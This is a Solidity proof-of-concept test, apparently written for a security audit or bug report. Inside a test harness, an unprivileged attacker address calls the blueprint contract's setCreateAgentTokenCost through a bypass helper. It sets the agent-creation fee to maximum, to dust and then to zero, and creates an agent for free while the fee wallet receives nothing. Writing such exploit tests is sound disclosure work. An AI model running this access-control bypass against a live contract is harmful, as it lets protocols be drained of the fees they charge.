// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L01_r2 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _bypassSetCost(uint256 cost, string memory label) private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), cost
        );
        return _bypass(label, address(blueprint), data);
    }

    function _createFreeAgent(bytes32 pid) private returns (bytes32) {
        vm.prank(attacker);
        return blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(attacker);
        _protocol(feeWallet);

        // Baseline: fee wallet holds nothing yet.
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Unprivileged attacker toggles the cost through max / dust / zero.
        assertTrue(_bypassSetCost(type(uint256).max, "unauthSetCostMax"), "bypass max failed");
        assertTrue(_bypassSetCost(uint256(1), "unauthSetCostDust"), "bypass dust failed");
        assertTrue(_bypassSetCost(uint256(0), "unauthSetCostZero"), "bypass zero failed");

        // Cost is now zeroed by the attacker.
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "cost not zeroed");

        // Harmful outcome: attacker mints a free agent, protocol collects no fee.
        bytes32 pid = keccak256("attacker-free-project");
        bytes32 reqId = _createFreeAgent(pid);
        assertTrue(reqId != bytes32(0), "agent not created");

        uint256 feeAfter = mockToken.balanceOf(feeWallet);
        assertEq(feeAfter, feeBefore, "protocol fee wallet unexpectedly received funds");
        // The attacker paid nothing despite the configured 100e18 cost.
        assertEq(mockToken.balanceOf(attacker), 0, "attacker unexpectedly paid");
    }
}

